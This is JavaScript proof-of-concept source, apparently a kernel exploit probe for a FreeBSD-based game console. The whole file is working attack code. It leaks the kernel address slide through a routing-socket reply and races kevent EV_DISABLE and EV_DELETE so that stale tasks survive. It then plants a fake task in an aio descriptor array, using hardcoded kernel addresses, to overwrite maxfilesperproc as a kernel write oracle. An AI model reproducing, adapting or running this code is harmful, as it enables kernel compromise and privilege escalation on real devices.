// probe543 — EVFILT -15 hold + AIO descriptor-array fake-task carrier (write oracle).
//
// Every proven piece together for the first time:
//   * -12 global-walk hold (probe532: blocks the SceFastTaskq worker)
//   * 48 past-due EV_DISABLE -15 victims (stale tasks survive the delete)
//   * persistent, fully user-copied aio_submit_cmd count=3 descriptor array
//     (0x78, zone 128) carries the fake task at +0x50/+0x58/+0x60
//   * RTM reply slide leak -> thunk 0xffffffff80472868+slide, target
//     maxfilesperproc 0xffffffff83b60428+slide
//   * poll(pfds,0x401,0) is EINVAL iff maxfilesperproc was overwritten.
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, socket: 97, recvfrom: 29,
  nanosleep: 240, kqueue: 362, kevent: 363, poll: 209, aio_submit_cmd: 669,
  pipe2: 687, setsockopt: 105, close: 6,
};
const N12 = 0x2000, CHUNK = 128, NCHUNK = N12 / CHUNK, KV = 48;
const LOW = [0x10000000, 0x20000000, 0x30000000];
const MAP_FIXED_EXCL = 0x5012;
const F12 = 0x0001fff4;
const F15V = 0x0019fff1;   // EV_ADD|EV_ONESHOT|EV_DISABLE
const F15D = 0x0002fff1;   // EV_DELETE
const THUNK0 = 0xffffffff80472868n;
const MAXF0 = 0xffffffff83b60428n;
const SCG = 0xffffffff83b5c310n, RET180 = 0xffffffff80d08650n;
let headCh = 0, bulkCh = 0, vicCh = 0, delCh = 0, desc = 0, userbuf = 0, out = 0;
let pfds = 0, rtmMsg = 0, opt = 0, rtmts = 0, sleep800 = 0, sleep3 = 0, pipefd = 0;
let ff = 0, sv = 0, zp = 0, np = 0, ev = 0;
let P = -1, zeroFd = -1, svR = -1, svW = -1, rtmFd = -1, pipeR = -1;
let kqS = -1, kqP = -1, kqV = -1;
let fillA = -2, fillB = -2, armHead = -2, arm0 = -2, basePoll = -2, baseEr = -1;
let slide = 0n, leakOk = 0, zeroRet = -2, blk = -2, armVic = -2, delRet = -2;
let postPoll = -2, postEr = -1, aio0 = -2, aioN = -2;
function fill12(base, count, ident0) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, F12); write32(b + 0xc, 1); write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function fillVic(flags, ts) {
  for (let i = 0; i < KV; i++) {
    const b = vicCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, flags); write32(b + 0xc, 0);
    write64(b + 0x10, ts); write64(b + 0x18, 0n);
  }
}
function fillDel() {
  for (let i = 0; i < KV; i++) {
    const b = delCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0); write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function buildPfds() {
  for (let i = 0; i < 0x401; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function buildDesc(fd) {
  for (let i = 0; i < 0x78; i++) write8(desc + i, 0);
  const thunk = THUNK0 + slide, target = MAXF0 + slide;
  write64(desc + 0x00, 0n); write64(desc + 0x08, 1n); write64(desc + 0x10, BigInt(userbuf)); write32(desc + 0x20, fd);
  write64(desc + 0x28, 0n); write64(desc + 0x30, 1n); write64(desc + 0x38, BigInt(userbuf)); write32(desc + 0x48, fd);
  write64(desc + 0x50, 0x100n);   // ta_pending
  write64(desc + 0x58, thunk);    // ta_func
  write64(desc + 0x60, target);   // ta_context
  write64(desc + 0x68, 0n);
  write32(desc + 0x70, fd);
}
function writeRtmMsg(base) {
  for (let i = 0; i < 0x400; i++) write8(base + i, 0);
  write16(base + 0, 0x1f0); write8(base + 2, 5); write8(base + 3, 4);
  write32(base + 12, 0x41); write32(base + 20, 0x1234);
  write8(base + 0x98, 0x58); write8(base + 0x99, 2);
  write32(base + 0x9c, 0x0100007f);
  write8(base + 0xf0, 0xff); write8(base + 0xf1, 28);
}
function poc_prepare() {
  headCh = malloc(0x20); bulkCh = malloc(CHUNK * 0x20); vicCh = malloc(KV * 0x20); delCh = malloc(KV * 0x20);
  desc = malloc(0x78); userbuf = malloc(0x100); out = malloc(16); pfds = malloc(0x401 * 8);
  rtmMsg = malloc(0x1400); opt = malloc(16); rtmts = malloc(16); sleep800 = malloc(16); sleep3 = malloc(16); pipefd = malloc(8);
  ff = malloc(0x1000); sv = malloc(8); ev = malloc(0x20);
  zp = malloc(8); np = malloc(8);
  const z = '/dev/zero'; for (let i = 0; i < z.length; i++) write8(zp + i, z.charCodeAt(i)); write8(zp + z.length, 0);
  const n = '/dev/null'; for (let i = 0; i < n.length; i++) write8(np + i, n.charCodeAt(i)); write8(np + n.length, 0);
  for (let i = 0; i < 0x1000; i++) write8(ff + i, 0xff);
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  write64(sleep800, 0n); write64(sleep800 + 8, 800000n);
  write64(sleep3, 0n); write64(sleep3 + 8, 3000000n);
  globalThis.POC_ROUNDS = 68;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [
    call(SYS.mmap, [LOW[0], 0x4000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP0'),
    call(SYS.mmap, [LOW[1], 0x4000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP1'),
    call(SYS.mmap, [LOW[2], 0x4000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP2'),
    call(SYS.open, [np, 0, 0], 'null'),
    call(SYS.open, [zp, 0, 0], 'zero'),
    call(SYS.socketpair, [1, 1, 0, sv], 'sp'),
    call(SYS.kqueue, [], 'kqS'), call(SYS.kqueue, [], 'kqP'), call(SYS.kqueue, [], 'kqV'),
    call(SYS.socket, [17, 3, 0], 'rtm'),
    call(SYS.pipe2, [pipefd, 0], 'pipe'),
    ER,
  ];
  if (R === 1) {
    if (P < 0) return [ER];
    writeRtmMsg(rtmMsg);
    fill12(headCh, 1, P);
    fill12(bulkCh, CHUNK, P);
    buildPfds();
    return [
      call(SYS.setsockopt, [rtmFd, 0xffff, 0x20, opt, 16], 'rtmsopt'),
      call(SYS.write, [rtmFd, rtmMsg, 0x1f0], 'rtmwrite'),
      call(SYS.nanosleep, [rtmts, 0], 'rtmsleep'),
      call(SYS.recvfrom, [rtmFd, rtmMsg + 0x400, 0x1000, 0, 0, 0], 'rtmrecv'),
      call(SYS.close, [rtmFd], 'rtmclose'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW0'),
      call(SYS.read, [svR, P, 0x1000], 'fillR0'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW1'),
      call(SYS.read, [svR, P + 0x1000, 0x1000], 'fillR1'),
      call(SYS.kevent, [kqS, headCh, 1, 0, 0, 0], 'armHead'),
      call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm0'),
      call(SYS.poll, [pfds, 0x401, 0], 'basePoll'),
      ER,
    ];
  }
  if (R >= 2 && R <= NCHUNK) {
    const c = R - 1;
    fill12(bulkCh, CHUNK, P + c * CHUNK);
    return [call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm' + c), ER];
  }
  if (R === NCHUNK + 1) {
    buildDesc(pipeR);
    fillVic(F15V, 0xffffffffffffffffn);
    fillDel();
    const calls = [
      call(SYS.read, [zeroFd, P, N12], 'zeroPage'),
      call(SYS.kevent, [kqS, 0, 0, ev, 1, rtmts], 'headBlock'),
      call(SYS.kevent, [kqV, vicCh, KV, 0, 0, 0], 'armVic'),
      call(SYS.nanosleep, [sleep800, 0], 'settle'),
      call(SYS.kevent, [kqV, delCh, KV, 0, 0, 0], 'delete'),
    ];
    for (let i = 0; i < 8; i++) calls.push(call(SYS.aio_submit_cmd, [0x1001, desc, 3, 1, out], 'aio' + i));
    calls.push(call(SYS.nanosleep, [sleep3, 0], 'afterHold'));
    calls.push(call(SYS.poll, [pfds, 0x401, 0], 'postPoll'));
    calls.push(ER);
    return calls;
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  const errnoAt = (p) => { try { const x = BigInt.asUintN(64, p); if (x < 0x800000000n || x >= 0x900000000n) return -1; return read_uint32(read_memory(Number(x), 4, 'e'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    P = -1; for (let i = 0; i < 3; i++) if (num(v[1 + i]) === LOW[i]) { P = LOW[i]; break; }
    zeroFd = num(v[5]);
    svR = -1; svW = -1; try { svR = u32(sv); svW = u32(sv + 4); } catch (e) {}
    kqS = num(v[7]); kqP = num(v[8]); kqV = num(v[9]);
    rtmFd = num(v[10]);
    pipeR = -1; try { pipeR = u32(pipefd); } catch (e) {}
    beacon('P543R', `P=${P}|zero=${zeroFd}|sp=${svR},${svW}|kq=${kqS},${kqP},${kqV}|rtm=${rtmFd}|pipe=${pipeR}`);
    return false;
  }
  if (R === 1) {
    const recv = num(v[4]);
    try {
      const a = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x180));
      const s1 = a - SCG, s2 = b - RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { slide = s1; leakOk = 1; }
    } catch (e) {}
    fillA = num(v[6]); fillB = num(v[8]); armHead = num(v[10]); arm0 = num(v[11]); basePoll = num(v[12]); baseEr = errnoAt(v[13]);
    beacon('P543L', `recv=${recv}|slide=0x${slide.toString(16)}|ok=${leakOk}|fill=${fillA},${fillB}|head=${armHead}|arm0=${arm0}|base=${basePoll}/${baseEr}`);
    return false;
  }
  if (R >= 2 && R <= NCHUNK - 1) return false;
  if (R === NCHUNK) { return false; }
  if (R === NCHUNK + 1) {
    zeroRet = num(v[1]); blk = num(v[2]); armVic = num(v[3]); delRet = num(v[5]);
    aio0 = num(v[6]); aioN = num(v[13]);
    postPoll = num(v[15]); postEr = errnoAt(v[16]);
    beacon('P543A', `zero=${zeroRet}|blk=${blk}|vic=${armVic}|del=${delRet}|aio0=${aio0}|aioN=${aioN}|post=${postPoll}/${postEr}|slide=0x${slide.toString(16)}`);
    return false;
  }
  beacon('P543', `leak=${leakOk}|blk=${blk}|del=${delRet}|post=${postPoll}/${postEr}`);
  return false;
}
function poc_finish() {}
